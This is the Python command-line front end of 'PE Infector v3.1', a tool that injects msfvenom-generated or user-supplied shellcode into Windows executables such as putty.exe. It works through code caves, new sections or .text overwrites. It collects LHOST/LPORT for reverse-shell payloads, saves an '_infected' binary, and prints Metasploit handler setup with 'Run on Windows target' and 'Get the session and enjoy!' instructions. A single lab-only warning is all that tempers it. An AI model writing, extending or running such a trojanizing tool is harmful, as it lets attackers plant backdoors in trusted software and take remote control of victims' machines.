"""Command line interface for pe_infector (interactive and argparse modes)."""

from __future__ import annotations

import argparse
import os
import sys
import traceback

from .infector import PEInfector
from .models import InjectionMethod, PEInfectorError, SessionState
from .payloads import PAYLOADS, PayloadGenerator

VERSION = "3.1"

BANNER = r"""
    ╔════════════════════════════════════════════════════════════════════╗
    ║                                                                    ║
    ║   ██████╗ ███████╗    ██╗███╗   ██╗███████╗███████╗ ██████╗████████╗
    ║   ██╔══██╗██╔════╝    ██║████╗  ██║██╔════╝██╔════╝██╔════╝╚══██╔══╝
    ║   ██████╔╝█████╗      ██║██╔██╗ ██║█████╗  █████╗  ██║        ██║  ║
    ║   ██╔═══╝ ██╔══╝      ██║██║╚██╗██║██╔══╝  ██╔══╝  ██║        ██║  ║
    ║   ██║     ███████╗    ██║██║ ╚████║██║     ███████╗╚██████╗   ██║  ║
    ║   ╚═╝     ╚══════╝    ╚═╝╚═╝  ╚═══╝╚═╝     ╚══════╝ ╚═════╝   ╚═╝  ║
    ║                                                                    ║
    ║        PE Infector v3.1 - Code Cave Injection Tool                 ║
    ║        Integrated Payload Generation | x86 & x64 Support           ║
    ║                                                                    ║
    ║        Author: avantguard cyber security                           ║
    ║        based on PE Infector v3 by Ugur Ates                        ║
    ║                                                                    ║
    ╚════════════════════════════════════════════════════════════════════╝
"""

METHOD_MENU: dict[str, InjectionMethod] = {
    "1": InjectionMethod.AUTO,
    "2": InjectionMethod.SECTION,
    "3": InjectionMethod.OVERWRITE,
}


def print_banner() -> None:
    """Print the startup banner."""
    print(BANNER)


def print_payload_menu() -> None:
    """Print the built-in payload selection menu."""
    print("\n" + "=" * 60)
    print("PAYLOAD SELECTION")
    print("=" * 60)
    print()

    for key, payload in PAYLOADS.items():
        print(f"  [{key}] {payload.name}")
        print(f"      {payload.description}")
        print()


# ---------------------------------------------------------------------------
# Interactive mode steps
# ---------------------------------------------------------------------------


def _step_target() -> PEInfector | None:
    """STEP 1: ask for the target PE file and load it."""
    print("\n" + "=" * 60)
    print("STEP 1: TARGET PE FILE")
    print("=" * 60)

    print("\n[?] PE Target (target file path):")
    target = input("    > ").strip()

    if not target:
        print("[!] File path required!")
        return None

    if not os.path.exists(target):
        print(f"[!] File not found: {target}")
        return None

    try:
        return PEInfector(target)
    except Exception as e:
        print(f"[!] PE loading error: {e}")
        return None


def _prompt_shellcode_file(infector: PEInfector) -> bool:
    """Ask for a raw shellcode file and load it."""
    print("\n[?] Shellcode file (.bin):")
    sc_path = input("    > ").strip()
    if not os.path.exists(sc_path):
        print(f"[!] File not found: {sc_path}")
        return False
    infector.load_shellcode_file(sc_path)
    return True


def _step_payload(infector: PEInfector, msfvenom_ok: bool, state: SessionState) -> bool:
    """STEP 2: select/generate the payload (or load a shellcode file)."""
    if not msfvenom_ok:
        # msfvenom not available: only shellcode files are possible.
        return _prompt_shellcode_file(infector)

    print_payload_menu()

    print("[?] Select payload (1-7) or 'c' for custom shellcode file:")
    choice = input("    > ").strip()

    if choice.lower() == "c":
        return _prompt_shellcode_file(infector)

    template = PAYLOADS.get(choice)
    if template is None:
        print("[!] Invalid selection!")
        return False

    payload_name = template.for_arch(infector.is_64bit)
    state.payload_name = payload_name

    print(f"\n[*] Selected payload: {template.name}")
    print(f"[*] Architecture: {'x64' if infector.is_64bit else 'x86'}")
    print(f"[*] Payload: {payload_name}")

    if "LHOST" in template.requires:
        print("\n[?] LHOST (Your IP address):")
        state.lhost = input("    > ").strip()
        if not state.lhost:
            print("[!] LHOST required!")
            return False

    if "LPORT" in template.requires:
        print("\n[?] LPORT (Listening port) [4444]:")
        state.lport = input("    > ").strip()
        if not state.lport:
            state.lport = "4444"

    try:
        shellcode = PayloadGenerator.generate(
            payload_name,
            lhost=state.lhost,
            lport=state.lport,
            extra_args=template.extra_args,
        )
    except PEInfectorError as e:
        print(f"[!] {e}")
        print("[!] Payload generation failed!")
        return False

    infector.set_shellcode(shellcode)
    return True


def _step_injection(infector: PEInfector) -> bool:
    """STEP 3: choose the injection method and run the injection."""
    print("\n" + "=" * 60)
    print("STEP 3: INJECTION METHOD")
    print("=" * 60)

    print("\n[?] Injection method:")
    print("    [1] Auto (code cave or new section)")
    print("    [2] Add new section")
    print("    [3] Overwrite .text section")

    method_choice = input("\n    > ").strip()
    method = METHOD_MENU.get(method_choice, InjectionMethod.AUTO)

    try:
        infector.inject(method=method)
    except Exception as e:
        print(f"\n[!] Injection error: {e}")
        traceback.print_exc()
        return False
    return True


def _step_output(infector: PEInfector) -> str | None:
    """STEP 4: choose the output path and save. Returns the path."""
    print("\n" + "=" * 60)
    print("STEP 4: OUTPUT")
    print("=" * 60)

    base, ext = os.path.splitext(infector.target_path)
    default_output = f"{base}_infected{ext}"

    print(f"\n[?] Output file [{default_output}]:")
    output = input("    > ").strip()
    if not output:
        output = default_output

    try:
        infector.save(output)
    except Exception as e:
        print(f"[!] Save error: {e}")
        return None
    return output


def _print_success(infector: PEInfector, state: SessionState, output: str) -> None:
    """Print the post-injection summary and optional listener instructions."""
    print("\n" + "=" * 60)
    print("INJECTION SUCCESSFUL!")
    print("=" * 60)

    print(f"""
    +-------------------------------------------------------------+
    |  Infected file: {output:<42} |
    |  Original EP:   {hex(infector.original_entry_point):<42} |
    |  New EP:        {hex(infector.new_entry_point):<42} |
    |  Method:        {infector.injection_method:<42} |
    +-------------------------------------------------------------+
    """)

    if state.lhost:
        print(f"""
    +-------------------------------------------------------------+
    |  NEXT STEPS:                                                |
    |                                                             |
    |  1. Start listener on Kali:                                 |
    |     msfconsole -q                                           |
    |     use exploit/multi/handler                               |
    |     set PAYLOAD {state.payload_name:<40} |
    |     set LHOST {state.lhost:<46} |
    |     set LPORT {state.lport:<46} |
    |     run                                                     |
    |                                                             |
    |  2. Run on Windows target:                                  |
    |     {output:<55} |
    |                                                             |
    |  3. Get the session and enjoy!                              |
    +-------------------------------------------------------------+
        """)

    print("\n[!] WARNING: Use only in lab environment!")


def interactive_mode() -> None:
    """Shellter-style interactive mode."""
    print_banner()

    msfvenom_ok, msfvenom_ver = PayloadGenerator.check_msfvenom()

    if msfvenom_ok:
        print(f"[+] msfvenom found: {msfvenom_ver}")
    else:
        print("[!] msfvenom not found!")
        print("    Metasploit Framework must be installed.")
        print("    Alternative: Use pre-made shellcode file (-s parameter)")
        print()
        use_file = input("[?] Continue with shellcode file? (y/n): ").strip().lower()
        if use_file != "y":
            return

    infector = _step_target()
    if infector is None:
        return

    infector.analyze_sections()

    state = SessionState()
    if not _step_payload(infector, msfvenom_ok, state):
        return

    if not _step_injection(infector):
        return

    output = _step_output(infector)
    if output is None:
        return

    _print_success(infector, state, output)


# ---------------------------------------------------------------------------
# Command line mode
# ---------------------------------------------------------------------------


def _resolve_shellcode(infector: PEInfector, args: argparse.Namespace) -> bool:
    """Obtain shellcode from ``-s`` (file) or ``-p`` (built-in payload)."""
    if args.shellcode:
        infector.load_shellcode_file(args.shellcode)
        return True

    if args.payload:
        template = PAYLOADS.get(args.payload)
        if template is None:
            print(f"[!] Invalid payload: {args.payload}")
            return False

        payload_name = template.for_arch(infector.is_64bit)

        try:
            shellcode = PayloadGenerator.generate(
                payload_name,
                lhost=args.lhost,
                lport=args.lport,
                extra_args=template.extra_args,
            )
        except PEInfectorError as e:
            print(f"[!] {e}")
            return False

        infector.set_shellcode(shellcode)
        return True

    print("[!] Shellcode required: use -s or -p")
    return False


def main(argv: list[str] | None = None) -> None:
    """Entry point: interactive mode without arguments, CLI mode otherwise."""
    parser = argparse.ArgumentParser(
        description=f"PE Infector v{VERSION} - Code Cave Injection Tool",
        epilog="Example: python pe_infector.py -t putty.exe -p 1 --lhost 192.168.1.100",
    )
    parser.add_argument("-t", "--target", help="Target PE file")
    parser.add_argument("-s", "--shellcode", help="Shellcode file (.bin)")
    parser.add_argument("-o", "--output", help="Output file")
    parser.add_argument("-p", "--payload", help="Payload number (1-7)")
    parser.add_argument("--lhost", help="LHOST (your IP)")
    parser.add_argument("--lport", help="LPORT (default: 4444)", default="4444")
    parser.add_argument(
        "--method",
        choices=[m.value for m in InjectionMethod],
        default=InjectionMethod.AUTO.value,
        help="Injection method",
    )

    args = parser.parse_args(argv)

    # Interactive mode if no arguments
    if len(sys.argv) == 1 and argv is None:
        interactive_mode()
        return

    if not args.target:
        parser.print_help()
        return

    print_banner()

    infector = PEInfector(args.target)
    infector.analyze_sections()

    if not _resolve_shellcode(infector, args):
        return

    infector.inject(method=InjectionMethod(args.method))

    output = args.output or f"{os.path.splitext(args.target)[0]}_infected.exe"
    infector.save(output)


if __name__ == "__main__":
    main()
